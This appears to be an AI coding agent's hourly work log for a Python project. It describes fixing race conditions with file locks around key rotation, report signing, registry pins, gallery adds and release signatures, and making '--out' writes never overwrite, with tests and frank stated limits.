rotate (coordinator still running)   ->  exit 0  "rotated 14df-e02f... -> 984d-1ba0..."
coordinator still serving            ->  14df-e02f..., 0 handovers
new job queued right after           ->  200, signed with 14df-e02f... (the key just retired)

two rotate runs overlapping:
  A: "rotated b2e4... -> 1855..."    B: "rotated 1855... -> aaaf..."
  history afterwards: [1855 -> aaaf]  <- handover #1 (b2e4 -> 1855) is gone

another overlap:
  A: "rotated 23c5... -> bb43..."    B: Traceback ... FileNotFoundError ... .tmp
  key file afterwards: 1892...       <- the key A printed for you to hand out exists nowhere

two workers on one rig swapping the same pinned key, 300 times each:
  138 + 122 of 600 crashed           (FileNotFoundError / FileExistsError)
```

What those mean in plain words:
- **Rotating while the coordinator runs** looked like it worked. But the running coordinator still had the old key in memory, kept handing it out and kept signing jobs with it. If you rotated *because* the old key might be stolen, the thief's key stayed in use until the next restart.
- **Two rotations overlapping** (two terminals, or a scheduled one plus a manual one) could throw away a handover. The old private key is deleted during a rotation, so nobody could ever sign that handover again. Every rig pinned to the old key would stop with "key CHANGED without a valid signed handover", and each one would need the new key typed in by hand. That's exactly what rotation exists to avoid.
- **Your two-card rig** runs one worker per card, and both keep the coordinator's key in the same file. If both followed a rotation at the same moment, one could crash on start-up because both used one temporary file name.

**Shipped (`key-lock-v1`)**
- **A lock file next to the signing key** (`coordinator-signing.key.lock`). A running coordinator holds a *shared* lock on it (several coordinators may share one key, as some test setups do). `rotate` needs it *exclusively*.
- **`rotate` refuses while a coordinator is running or another rotation runs**, says which (with its process number), and changes nothing: "a coordinator is running with this signing key (process 626, ...). Stop it first, then rotate, then start it again ... Nothing was changed."
- **A coordinator won't start during a rotation**, and won't start if its key file changed between reading it and taking the lock (a rotation slipped in while it was starting).
- **Temporary files with names of their own** for the history file and for the rig's pinned key, removed if a write fails.
- **Operator health** shows `signing_key_lock`. Nothing to clean up after a crash: the operating system drops the lock, even after `kill -9`. The lock file is owner-only, a planted link is refused, and only a strict `pid=... since=... role=...` note is ever printed.

**Proof**
- The same runs after the fix: rotate under a running coordinator → exit 2 with the message, coordinator still serving the one key on disk; overlapping rotations → one handover, one clean refusal, and the key printed is the key on disk; pin swaps → 0 of 600 fail.
- 18 tests in `tests/test_key_lock.py`: one starts a real uvicorn, several start a real second process at the exact moment the first is between reading and writing. **16 fail on the old code.** The other 2 check things that must stay true (the lock is free after `kill -9`, and the note pattern is strict).
- I broke the new code 20 ways on purpose (shared lock for rotate, exclusive for the coordinator, no lock on either side, no re-check at start-up, lock not released at shutdown or after a refusal, wrong message picked, links followed, file checks skipped, lock file open to all, any note printed, no note, the shared temp names back, temps not cleaned up, the command line showing a traceback, health always "held"): **20 of 20 caught**. The first run missed the last one, so I added a check that a released lock says so.
- Lint (ruff): the new files are clean. `app/main.py` and `app/key_rotation.py` show the same old import-order notes as before.
- **Full suite on the working tree: 3,670 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in the foreground in two halves. A first run started in the background showed 4 failures, all in `tests/test_child_stop.py`, all about SIGHUP and Ctrl-C: a background job starts with those signals switched off, which is exactly what those tests check. They pass in the foreground. On the committed tree the release check that needs a clean tree also passes, so 3,671 passed and 1 skipped (the root-only test). Before this change: 3,653 passed.

**Honest limits:** the lock only works on one machine. There's no lock on Windows or for a key on a network drive, and `uvicorn --lifespan off` skips the coordinator's side. A tool that reads the key without this lock (`python -m app.rewards report --sign`, or your own script) isn't stopped, and neither is replacing the key file by hand. Nothing here ran on a GPU.

**What you learned**
1. **A rule written only in the instructions isn't a rule yet.** "Stop the coordinator first" was in the README for weeks. The code now checks it, which is the same lesson as `--workers 4` two hours ago.
2. **A program keeps its own copy of a key in memory.** Changing the file on disk doesn't change what a running program uses. That's why the coordinator has to be stopped, and why it now re-checks the file as it starts.
3. **Shared vs. exclusive locks.** Many readers can hold a *shared* lock together (several coordinators using one key); one writer needs it *exclusively* (the rotation). It's the same idea as a library book that many people can read in the room but only one can take home to rewrite.
4. **Some mistakes can't be undone, so stop them up front.** A lost handover can't be signed again because the old private key is already gone. When there's no undo, the only safe fix is to refuse the second run before it changes anything.

## 2026-12-05 (UTC): signing a report never overlaps a key rotation (0.5.124)

**Why this, this hour.** The open PR's CI is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another pass of the "code audit" item. Last hour's entry ended with an honest limit: "a tool that reads the key without this lock (`python -m app.rewards report --sign` ...) isn't stopped." So I checked whether that limit actually hurts.

**Found (on 0.5.123, real processes).** A real `key_rotation rotate` paused at the moment between saving the new handover and swapping the new key in (a slow disk is enough), and the two other tools run against it:

```
rotate (paused after saving its handover)
rewards report --sign          ->  exit 0  "wrote r.json ... signed_by=04b8-3ba0-11df-ddc8"   (the OLD key)
key_rotation show              ->  exit 2  "a rotation was interrupted; run `python -m app.key_rotation rotate` to finish it"
rotate finishes                ->  exit 0  "rotated 04b8-... -> 5ead-..."
publish_report would say       ->  "signed by 04b8-..., a key handed over at 1796483454, but the period
                                    ends at 1796483455: a retired key can't have signed it (old key stolen or kept?)"
```

What those mean in plain words:
- **The report was signed with the key being thrown away.** It said "done", the ledger noted that period as signed, and the public logbook would later refuse it, with a message that makes it look like a thief signed it. If you rotated *because* the key might be stolen, that's exactly the confusion you don't want.
- **`show` gave the wrong advice.** It told you to "finish" a rotation that was still running.
- **One more gap:** `rotate` read the clock *before* it took the lock, so a report signed a split second earlier with the old key could still end one second "after" the rotation and be refused the same way.

**Shipped (`key-read-v1`)**
- **Both tools now hold the key's *shared* lock while they read it.** During a rotation they stop at once and change nothing: "a key rotation is running on this signing key (process 556, ...). Wait for it to finish, then try again ... Nothing was signed or recorded."
- **A rotation refuses while they read the key** ("a reward report is being signed with this key ... Wait a moment and rotate again ... Nothing was changed.").
- **A running coordinator and any number of readers share the lock**, so signing a report while the coordinator runs works as before.
- **The lock's note stays honest.** A reader that finds the lock free writes its own note; one that finds a coordinator there leaves the coordinator's note alone. Otherwise, after one report, `rotate` would blame "a report being signed" by a process long gone instead of naming the running coordinator.
- **`rotate` reads the clock after it takes the lock**, and `--sign` loads the key without ever creating a new one.

**Proof**
- The same paused rotation after the fix: `report --sign` → exit 2 with the message, no file written, no signed period recorded; `show` → "a key rotation is running"; the rotation finishes; a report signed afterwards carries the new key and passes the publish check.
- 22 tests in `tests/test_key_read.py`, using real second processes (one is a real `rotate` paused at exactly that moment). **15 fail on the old code.** The other 7 check things that must stay true (a report signed just before a rotation still publishes, a missing key is never created, a killed signer frees the lock, only strict notes are printed).
- I broke the new code 16 ways on purpose (no lock for `--sign` or `show`, the clock read before the lock again, no shared lock after the exclusive check, note always or never written, wrong messages picked, any note printed, unknown roles allowed, lock never released, `load` back to `load_or_create`): **15 of 16 caught**. The missed one (`load_or_create`) only matters if the key file is deleted in the instant between two lines, which a test can't show without faking a race. I also removed one change the breaks showed was redundant (an extra error type already covered by `ValueError`).
- Lint (ruff): the new files are clean; `app/rewards.py` and `app/key_rotation.py` show the same old notes as before.
- **Full suite on the working tree: 3,692 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in the foreground in two halves. Before this change: 3,670 passed on the working tree. On the committed tree the release check that needs a clean tree also passes, so **3,693 passed and 1 skipped** (the root-only test).
- **CI caught a flaky old test, not this change.** One of the two CI runs failed `test_blend_check.py::test_when_nothing_blends_in_nothing_is_sent_and_the_pool_is_unchanged`: it checks that the pool tool never prints a question's length (`450`), but hidden-test ids are random hex and this run's id was `450fa6c9ef33`. About 1 run in 100 would hit that by chance. The test now looks past the ids it was given and still fails if `450` appears anywhere else; nothing was skipped.

**Honest limits:** same as last hour's lock (one machine, nothing on Windows, not for a key on a network drive). A script of your own that reads the key isn't stopped. Signing through the coordinator's API (`GET /v1/rewards/report?sign=true`) uses the key the running coordinator holds, which its own lock already covers. Nothing here ran on a GPU.

**What you learned**
1. **Write down your limits, then come back to them.** Last hour's "honest limits" line pointed straight at this hour's bug. A known gap you write down is a to-do list; one you don't is a surprise.
2. **Readers need a lock too, not only writers.** Reading something while it's half-changed gives you a mix of old and new: here, the old key with a history that already says it's retired.
3. **When you check the time matters.** `rotate` read the clock, then waited for the lock. Anything that happened in between looks like it happened "after" the rotation. Read the clock once you hold the lock.
4. **A note on a shared lock can lie.** Many processes can hold a shared lock, but only one note fits in the file. So a short visitor (a report being signed) shouldn't overwrite the note of the long-running holder (the coordinator).

## 2026-12-05 (UTC): one change at a time to the public logbook (0.5.125)

**Why this, this hour.** The open PR's CI is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another pass of the "code audit" item. The last three hours each found a file that two commands could change at once (the hidden-test pool, the signing key). I looked for the next file like that, and the most important one left was the public logbook: `reports/`, which goes live on the site and where nothing published can ever be replaced.

**Found (on 0.5.124, real processes).** `publish_report add` checks a period against what is already published, then writes it. I paused the first `add` right after its checks (a slow disk is enough) and started a second one:

```
add report-2 (period UNTIL..T0+400)   -> exit 0  "published 2027-01-15T0801Z_2027-01-15T0806Z"
add report-3 (period UNTIL..T0+500)   -> exit 0  "published 2027-01-15T0801Z_2027-01-15T0808Z"
publish_report check                  -> "overlaps the period before it"
                                         "'previous' doesn't name the period before it"

add report-1  (same one, twice)       -> exit 0  "published ..."
                                      -> exit 1  Traceback ... OSError: [Errno 39] Directory not empty
```

What those mean in plain words:
- **Both said "published", and the logbook broke.** Both runs checked against the same old index, so neither saw the other. CI would turn red on the pull request, and the only fix is deleting a published period by hand, which the logbook is built never to do.
- **The same command twice crashed** with a Python error instead of a plain message.
- **One more gap:** every run wrote `index.json` through the same temporary name (`index.json.partial`), so one run could swap in another's half-written index. A link planted under that name even sent the index into another file.

**Shipped (`publish-lock-v1`)**
- **`add` and `keys` now hold a lock** (`reports.lock`, next to `reports/`) from their first check to their last write. A second one stops at once: "another publish_report command is changing this reports folder (`publish_report add`, process 805, ...). Wait for it to finish, then run this one again ... Nothing was changed."
- **`reports.lock` is in a new `.gitignore`** at the repo root, so it is never committed or put on the site.
- **`check` and `add --dry-run` still run any time**: they only read.
- **The index is written through a temporary file of its own**, removed if the write fails, and readable by everyone as before.

**Proof**
- The same two runs after the fix: one `published`, one `refused` (exit 2, no traceback), and `check` passes.
- 18 tests in `tests/test_publish_lock.py`, most with a real second process started while the first is between its checks and its writes. **12 fail on the old code.** The other 6 check things that must stay true (`check` and `--dry-run` still work while it's held, the lock is free after `kill -9`, after a refusal and after success).
- I broke the new code 14 ways on purpose (no lock for `add` or `keys`, lock dropped before writing, shared instead of exclusive, links followed, file checks skipped, any note printed, no note, lock file open to all, any command name allowed, wrong lock path, the shared temp name back, no cleanup after a failed write, index not readable by everyone): **14 of 14 caught**.
- Lint (ruff): the new files are clean; `app/publish_report.py` shows the same 2 old notes as before.
- **Full suite on the working tree: 3,710 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in the foreground in two halves. Before this change: 3,692.

**Honest limits:** same machine only, like the other locks; nothing on Windows or for a folder on a network drive. Two people publishing from two different clones aren't stopped by this: that shows up as a merge conflict on `reports/index.json` in the pull request, and CI's `check` refuses the result. Nothing here ran on a GPU, and no period has been published yet (that still waits for real rigs).

**What you learned**
1. **"Check, then write" needs a lock around both.** If two runs both check before either writes, both checks pass on the same old picture. The lock makes the second run look at the picture *after* the first one is done.
2. **The worst bugs are the ones that say "done".** A crash is annoying, but two clean "published" messages that leave a broken logbook are worse: you'd only find out when CI turns red.
3. **Some things are built to never be undone.** The logbook never replaces a published period, which is what makes it trustworthy. That same rule means a mistake can't be fixed later, so it has to be stopped before it happens.
4. **A `.gitignore` keeps working files out of the repo.** `reports.lock` is a scratch file for your machine only; listing it there means `git add` skips it, so it never reaches GitHub or the website.

## 2026-12-05 (UTC): one model pin at a time (0.5.126)

**Why this, this hour.** The open PR's CI is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another pass of the "code audit" item. The last four hours each put a lock on a file that two commands could change at once. The next file like that is the model registry (`models/registry.json`), and it matters because pinning the first model is your very next rig step.

**Found (on 0.5.125, real processes).** `model_registry pin` reads the registry, hashes the model file (seconds for the 400 MB model, longer for anything bigger), then writes the whole registry back from what it read at the start. I paused the first pin right after hashing and ran a second one:

```
pin a a1.gguf   (paused after hashing)
pin b b1.gguf                          -> "pinned b: sha256=6c52..."
first pin finishes                     -> "pinned a: sha256=ab78..."
model_registry list                    -> a PINNED, b unpinned        <- b's pin was undone

pin a a1.gguf   (paused after hashing)
pin a a2.gguf   (no --replace)         -> "pinned a: sha256=3fac..."
first pin finishes (no --replace)      -> "pinned a: sha256=ab78..."   <- silently replaced
registry says a = ab78...
```

What those mean in plain words:
- **A pin could undo another pin.** Both terminals said "pinned", but model `b` ended up unpinned, so jobs for it would be refused as "not pinned" with nothing to say why.
- **A pin could be replaced without `--replace`.** `--replace` exists so a pin never changes by accident. Two pins at once got around it, and the terminal that printed `3fac...` was wrong about what is pinned. Hidden-test answers are tied to the pinned file, so answers made from that file would all be wasted.

**Shipped (`registry-lock-v1`)**
- **`pin` hashes first, without changing anything.** Then it takes a lock (`models/registry.json.lock`, git-ignored) and, holding it, reads the registry again, checks again and writes. A pin that finished in the meantime is kept and checked against.
- **A second pin waits a moment instead of failing.** The lock is held for milliseconds, so a second pin waits up to 10 seconds for it rather than making you hash a big file again. If the holder is stuck, it stops: "another model_registry pin is changing this registry (`model_registry pin`, process <its number>, ...) ... Nothing was changed."
- **An unknown model is still refused before any hashing**, and readers (`list`, `verify`, the coordinator, the hidden-test pool) never wait.

**Proof**
- The same runs after the fix: both models pinned; for the same model, one `pinned` and one `not pinned: a is already pinned to a different file (sha256 3fac...); use --replace`, naming the pin that really won.
- 19 tests in `tests/test_registry_lock.py`, most with a real second process started while the first is hashing or writing. **9 fail on the old code.** The other 10 check things that must stay true (the same file pinned twice is fine, `--replace` still works and the last terminal tells the truth, readers don't wait, the lock is free after `kill -9`, after a refusal and after success, and nobody holds the lock while a file is hashed).
- I broke the new code 15 ways on purpose (no lock, no second read under the lock, no early unknown-model check, no re-check under the lock, `--replace` check skipped, the busy message not caught, shared instead of exclusive, never waiting, links followed, file checks skipped, any note printed, no note, lock file open to all, wrong lock path, any wait allowed): **15 of 15 caught**.
- One old test (`test_a_crash_while_pinning_leaves_the_old_registry`) listed every file next to the registry after a crashed pin, to prove no temporary file was left. It now allows the lock file by name and still fails on any leftover temporary file.
- Lint (ruff): the new files are clean; `app/model_registry.py` shows the same 4 old notes as before.
- **Full suite on the working tree: 3,729 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in the foreground in two halves. Before this change: 3,710.

**Honest limits:** same machine only, like the other locks; nothing on Windows or for a registry on a network drive. An editor or a script of your own that writes `registry.json` isn't stopped. No model was downloaded and nothing ran on a GPU.

**What you learned**
1. **Do the slow part before you take the lock.** Hashing a big file takes a while; writing a small JSON file takes milliseconds. Hold the lock only for "read, check, write", and other commands barely notice it.
2. **If you read before the slow part, read again after it.** The registry you read before hashing may be stale by the time you write. Reading it again under the lock is what keeps someone else's pin.
3. **A safety switch only works if it's checked at the right moment.** `--replace` was checked against an old copy of the registry, so two pins at once slipped past it. A check is only as good as the freshness of what it looks at.
4. **Waiting can be kinder than refusing.** The earlier locks stop at once because their holders can run for minutes. This lock is held for milliseconds, so a short wait saves you from redoing a long hash for nothing.

## 2026-12-05 (UTC): one meme gallery add at a time (0.5.127)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another pass of the "code audit" item. The last five hours each put a lock on a file two commands could change at once. The next one is the Meme Lab gallery list (`assets/memes/gallery.json`). It matters because it is public: whatever lands in `assets/memes/` is on the site and on GitHub for good.

**Found (on 0.5.126, real processes).** `meme_gallery add` checks the gallery, checks the name isn't taken, reads the list, then writes the cleaned picture and the whole list back from what it read. I paused the first add just before it wrote and ran a second one:

```
add p1.png --name boat-a   (paused before writing)
add p2.png --name boat-b                 -> "added boat-b.png ... gallery check: ok"
first add finishes                       -> "added boat-a.png ... gallery check: PROBLEMS"
meme_gallery check                       -> FAIL boat-b.png is in assets/memes/ but not in gallery.json

add p1.png --name boat     (paused before writing)
add p2.png --name boat                   -> "added boat.png ... gallery check: ok"
first add finishes                       -> "added boat.png ... gallery check: ok"
gallery has one boat.png: the FIRST picture, with the first alt text   <- the second one is gone
```

What those mean in plain words:
- **Two different pictures: one dropped off the list.** Both terminals said "added", but the second picture sat in the folder unlisted. CI would refuse the push, and if pushed anyway, that picture is public on GitHub without ever being shown on the page.
- **Same name: one picture silently replaced the other.** Both terminals said "added" and "ok". Nothing anywhere said the second meme was thrown away.

**Shipped (`gallery-lock-v1`)**
- **`add` cleans the picture first, without changing anything.** Then it takes a lock (`.meme-gallery.lock` at the top of the repo, git-ignored, outside `assets/` so it never reaches the site) and, holding it, checks the gallery, the name and the 60-meme limit, writes, and checks again.
- **A second add waits a moment instead of failing.** The lock is held for well under a second, so a second add waits up to 10 seconds. If the holder is stuck, it stops: "another meme_gallery add is changing this gallery (`meme_gallery add`, process <its number>, ...) ... Nothing was changed."
- **`check` and `inspect` never wait**, and bad input (a bad name, empty alt text, a damaged or missing picture) is still refused before the lock is touched.

**Proof**
- The same runs after the fix: both pictures listed and `check` passes; for the same name, one `added boat.png` and one `not added: boat.png is already in the gallery folder; pick another --name`, with the first picture and its alt text kept.
- 22 tests in `tests/test_gallery_lock.py`, most with a real second process started while the first is about to write. **8 fail on the old code.** The other 14 check things that must stay true (the lock is free after `kill -9`, after a refusal, after success and after a failed write; `check` and `inspect` don't wait; bad input never touches the lock; the picture is cleaned without the lock; the gallery is checked again under it; a link, a pipe or a file others can change is refused as the lock file).
- I broke the new code 16 ways on purpose (no lock, gallery check skipped under the lock, name check skipped, list read before the lock and used, busy not turned into a plain message, never waiting, shared instead of exclusive, links followed, file checks skipped, any note printed, no note, lock file open to all, lock inside the gallery folder, any wait allowed, lock held while cleaning, no cleanup after a failed list write): **16 of 16 caught**. A 17th (reading the list early but never using it) changes nothing.
- Lint (ruff): the new files are clean; `app/meme_gallery.py` shows the same 1 old note as before.
- **Full suite on the working tree: 3,751 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in the foreground in two halves. Before this change: 3,729.

**Honest limits:** same machine only, like the other locks; nothing on Windows or for a folder on a network drive. A picture copied into the folder by hand, or an editor saving `gallery.json`, isn't stopped (CI's `check` still catches an unlisted or uncleaned picture). Two people adding from two different clones show up as a merge conflict. Nothing here ran on a GPU, and the gallery itself is still empty.

**What you learned**
1. **"Both said OK" is not proof both happened.** Each run checked a picture of the gallery that was already out of date by the time it wrote. Only a check after both had finished showed the damage.
2. **A name check is only safe if nobody can take the name between the check and the write.** Two adds both saw "boat.png is free" and both wrote it. Putting the check and the write under one lock closes that gap.
3. **Keep working files out of the public folder.** The lock sits at the top of the repo, not in `assets/`, and is git-ignored, so it can never end up on the website.
4. **The same fix shape keeps coming back.** Do the slow, harmless part first (cleaning the picture), then lock only around "check, write, check again". Once you know the pattern, you can spot the next file that needs it.

## 2026-12-05 (UTC): one release sign at a time (0.5.128)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another pass of the "code audit" item. Last hour's entry ended: "once you know the pattern, you can spot the next file that needs it." I searched `app/` for every command that reads a shared file and writes it back without a lock. The one left was the release signature file (`release.sigs.json`), which `python -m app.release sign` adds to. It matters because a release only counts once at least 2 different people have signed it, so a lost signature is a lost vote.

**Found (on 0.5.127, real processes).** `sign` reads the signature file, checks it, adds its own signature and writes the whole file back. I paused the first signer just before it wrote and ran a second:

```
alice signs                              -> "Signed as alice"
bob signs   (paused before writing)
carol signs                              -> "Signed as carol"
bob finishes                             -> "Signed as bob"
signatures in the file: alice, bob       <- carol's is gone

alice signs (paused, no file yet)
bob signs                                -> "Signed as bob"
alice finishes                           -> Traceback ... FileExistsError

bob signs (paused), bob signs again      -> both "Signed as bob"
```

In plain words: **three people signed and the file only has two**, and nothing said so. On a "2 of 3" release that can make a release look a signature short, or let carol believe her name is on a release it isn't on. The other two cases are a raw crash and a "Signed" that wasn't true.

How likely is it? Less than the earlier locks: the plan is for each signer to sign on their own computer. It happens when signers share one machine (a signing laptop, or you rehearsing with two keys in two terminals). It costs little to close, so I closed it.

**Shipped (`release-lock-v1`)**
- **`sign` makes the signature first, without the lock.** The signature covers only the release, never the signature file, so nothing here needs to wait. Bad input (a bad name, a missing key, a broken release) is still refused before the lock is touched.
- **Then it locks, re-reads, re-checks and writes.** The lock file is `release.sigs.json.lock` next to the signature file, git-ignored (`*.sigs.json.lock` in the root `.gitignore`).
- **A second signer waits a moment instead of failing.** The lock is held for milliseconds, so a second signer waits up to 10 seconds. If the holder is stuck it stops: "another release sign is changing this signature file (`release sign`, process <its number>, ...) ... Nothing was changed."
- **A signature file created meanwhile by something that doesn't lock** (an editor, your own script) is never overwritten: a plain "appeared while signing; sign again" instead of a traceback.
- **`verify` never waits.**

**Proof**
- The same runs after the fix: alice, bob and carol all in the file; the first two signers both sign with no traceback; the same signer twice gives one `Signed as bob` and one `error: bob has already signed this release`.
- 20 tests in `tests/test_release_lock.py`, most with a real second process started while the first is about to write. **14 fail on the old code.** The other 6 check things that must stay true (the lock is free after `kill -9`, after success and after a refusal; `verify` doesn't wait; bad input is refused before the lock; git ignores the lock file; the wait is capped).
- I broke the new code 15 ways on purpose (no lock, shared instead of exclusive, never waiting, links followed, file checks skipped, any note printed, no note, lock file open to all, busy not turned into a plain message, wrong lock path, any wait allowed, the `.gitignore` line removed, signing inside the lock, an unsafe lock file not turned into a plain message, the "file appeared" case not caught): **15 of 15 caught**. The last one was missed at first, so I added a test for it.
- Lint (ruff): the new files are clean; `app/release.py` shows the same 2 old notes as before.
- **Full suite on the committed tree: 3,772 passed, 1 skipped** (the root-only test; the release check that needs a clean tree ran this time). Before this change: 3,751. One honest note: my first full run showed 3 failures in `tests/test_child_stop.py`. I had started the run with `nohup`, which tells the whole run to ignore the hang-up signal (SIGHUP), and those 3 tests check exactly that signal. Run normally they all pass (16 of 16), and under `nohup` they fail on their own too, so it was how I ran them, not the code.

**Honest limits:** same machine only, like the other locks; nothing on Windows or for a folder on a network drive. Signers who each sign on their own computer and combine the file through git get a merge conflict instead (that was already the case). No real signer keys exist yet and no release has been signed: choosing signers is still your step (USER_TODO.md). Nothing ran on a GPU.

**What you learned**
1. **A "vote" file is only as good as its last write.** Each signer added their name to the copy they had read. Whoever wrote last decided which names survived, and the others were never told.
2. **Do the work that doesn't depend on the shared file before locking it.** Making a signature only needs the release and your key, so it happens first; the lock then covers just "read, check, add, write", a few milliseconds.
3. **A crash is a message nobody wrote.** The `FileExistsError` traceback came from a "this file must not exist yet" safety check that two signers both passed. Under the lock that can't happen, and if a file still appears from outside, the tool now says so in plain words.
4. **Rank by how likely, not only by how bad.** This race is less likely than the earlier ones (signers usually use their own machines), so the log says so. Being honest about likelihood keeps the to-do list in the right order.

## 2026-12-05 (UTC): `rewards report --out` never overwrites (0.5.129)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another pass of the "code audit" item. Last hour finished the "one at a time" sweep, so this time I looked at a different question: **which tools write a file without checking what is already there?** Every tool that saves a result refuses to overwrite, except one: `python -m app.rewards report --out <file>`, the command that saves a signed reward report. It used a plain "write this text to this name".

**Found (on 0.5.128, real runs):**

```
sign period 1 --out period-1.json        -> exit 0, file holds period 0..60
sign period 2 --out period-1.json        -> exit 0, "wrote period-1.json"
                                            file now holds period 60..120   <- period 1's signed report is gone
--out period-3.json (a link to notes.txt) -> exit 0, notes.txt now starts with '{ "checks": ...'
--out reports-typo/p.json                -> Traceback: FileNotFoundError
                                            ledger "signed" records: 3 -> 4, no file
--out data/prototype.sqlite3 (the ledger) -> exit 0, ledger file now starts with '{\n  "checks"'
```

In plain words:
- **Re-using a file name lost a signed report without a word.** Signing period 2 into "period-1.json" (a shell-history re-run is enough) threw away period 1's signature.
- **A typo in the folder name crashed** after the ledger had already written "this period was signed", so the signature was made, recorded and lost.
- **One tab-completion slip could wipe the ledger**, the file that holds every rig, job, result and hidden-test answer.

**Shipped (`report-out-v1`, new `app/out_file.py`)**
- **The name is checked first, before anything is built, signed or recorded.** It must not exist in any form (file, folder, link, even a link to nothing) and its folder must exist. Otherwise one plain line, exit 2: "not written: ... already exists (a file); pick another --out name or move the old one away. Nothing was signed or changed."
- **Whole or not at all.** The report is written in full under a temporary name of its own, flushed to disk and made readable by others (it gets published). Only then is the signature recorded, and only then does the file get its real name, using a hard link, which can never replace an existing name. A full disk while writing records nothing and leaves nothing behind.
- **A file that appears in that split second** (an editor saving there) is kept, and the message says the ledger counts the period as signed and that this is harmless: sign again with another name.
- **A USB stick formatted as FAT** has no hard links, so the tool falls back to "create this name only if it's free". Only there can a power cut mid-write leave a short file, and `rewards verify` refuses a short file.
- Printing to the screen (no `--out`) is unchanged, byte for byte.

**Proof**
- The same runs after the fix: all four refused with one line, exit 2; period 1's file unchanged; notes.txt unchanged; the ledger's "signed" count unchanged by the typo; the ledger still a working database.
- 16 tests in `tests/test_report_out.py`. **10 fail on the old code.** The other 6 check things that must stay true (the saved file matches what's printed, is 0644 with no temp file left; the FAT fallback never overwrites either; the helper's edge cases).
- I broke the new code 16 ways on purpose (follow links in the "exists" check, skip the folder check, use a rename that replaces, leave the file owner-only, never remove the temp name, keep a half-written temp file, let a disk error become a traceback, let the fallback overwrite, no fallback, fallback following the umask, no early check, write the file after recording, keep the temp file when recording fails, no "recorded" note, keep the temp file on a refusal, unsigned reports writing directly): **16 of 16 caught.** Three were missed on the first try, so I tightened the tests (a link to nothing and a folder must be refused *before* signing; the fallback must give 0644 under a strict umask; a plain refusal after writing must leave no temp file).
- One older test (`test_scoring_v2.py`) saved four reports to the same name, relying on the overwrite. It now uses four names and still checks the same things.
- Lint (ruff): the new files are clean; `app/rewards.py` shows the same 3 old notes as before.
- **Full suite on the working tree: 3,787 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in the foreground in two halves. Before this change: 3,772. After committing, the release check that needs a clean tree ran and passed too (`tests/test_release.py`, 54 of 54), so **on the committed tree: 3,788 passed, 1 skipped** (the root-only test).

**Honest limits:** this stops slips and races on one machine, not someone who can already write to the reports folder (they could edit a report afterwards anyway; the signature is what protects its content). Three other tools still replace an existing `--out` name: `ledger_copy compare --out` (whole-or-nothing, via a temporary file) and the site and accessibility checkers' `--out` (a plain write). They only hold check results anyone can re-make in seconds, so I left them; they'd be a small follow-up with the same helper. No real period has been signed yet. Nothing ran on a GPU.

**What you learned**
1. **"Save as" is a decision, not a detail.** A tool that silently replaces whatever has the same name turns a habit (re-using last month's command) into lost work. Refusing and saying "pick another name" costs one retype.
2. **Check the cheap things before the expensive, permanent ones.** The folder and name are checked before the report is signed, so a typo now costs nothing instead of a recorded-but-lost signature.
3. **Order the steps so a crash leaves the safe state.** File written in full, then signature recorded, then the name given. If anything fails partway, the worst case is "the ledger thinks the period is signed and you sign again", never "a report exists that the ledger doesn't know about".
4. **A hard link is a "save only if the name is free" button.** Renaming a file over a name replaces it; linking a file to a name fails if the name is taken. That one choice is what makes "never overwrite" hold even in a race.

## 2026-12-05 (UTC): the checkers' `--out` never overwrites either (0.5.130)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another "code audit" pass. Last hour's entry ended with a named follow-up: three other tools still replaced an existing `--out` file. I looked at all six tools that save a check result with `--out`, not just those three.

**Found (on 0.5.129, real runs):**

```
a11y_check --out ledger.sqlite3        -> exit 0, file now starts with '{ "format": "bnh-a11y-check/1"'
site_check static --out link.json      -> exit 0, notes.txt (what the link points at) now holds the JSON
site_check static --out typo/x.json    -> Traceback: FileNotFoundError (after the whole check ran)
workflow_check --out dangle.json       -> ran the whole check, then "[Errno 17] File exists"
```

In plain words:
- **The site and accessibility checkers replaced whatever had the name.** A ledger was my stand-in: one tab-completion slip and every rig, job and hidden-test answer is gone.
- **A link was followed**, so the result landed in some other file.
- **A typo in the folder crashed** after all the work was done. For the live site check, that's after every request to the site.
- **`ledger_copy compare` wrote through one fixed temporary name** (`compare.json.partial`), so two runs at once trampled each other, and it renamed over a file that appeared meanwhile.
- **The other three checkers refused an existing file already**, but a link to nothing slipped through until after the check, and a full disk left a short, broken JSON file behind.

**Shipped (`out-file-v2`)**
- **All six now check the name before doing any checking.** Must not exist in any form; folder must exist. Otherwise one line, exit 2: "not written: ... already exists (a file); pick another --out name or move the old one away. Nothing was checked or written."
- **Whole or not at all.** Same helper as last hour (`app/out_file.py`): written under a temporary name of its own, then given its real name with a hard link (which can never replace anything), readable by others (0644).
- **One catch I nearly missed.** The helper got `say` (safe printing) from `worker_guard`, which needs the `httpx` package. The live site check runs on GitHub **with no packages installed**. I checked with a bare Python: the old helper fails to import there. Wiring the site checker through it unchanged would have broken that workflow the next time you clicked it. The helper now imports only the standard library and `screen`, and a test keeps it that way.
- Printing to the screen (no `--out`) is unchanged.

**Proof**
- The same runs after the fix: refused with one line, exit 2. The stand-in ledger and notes file were unchanged, and nothing was created. A fresh name writes a 0644 file with no temporary file left over.
- 40 tests in `tests/test_check_out.py` (6 tools x 6 cases: success, existing file, link, link to nothing, missing folder, full disk; plus compare's temporary name, a file appearing mid-compare, printing without `--out`, and the "no packages" import check). **39 fail on the old code.** Each tool's real check is replaced by a stub, so the tests are only about `--out` and run in 0.3 s.
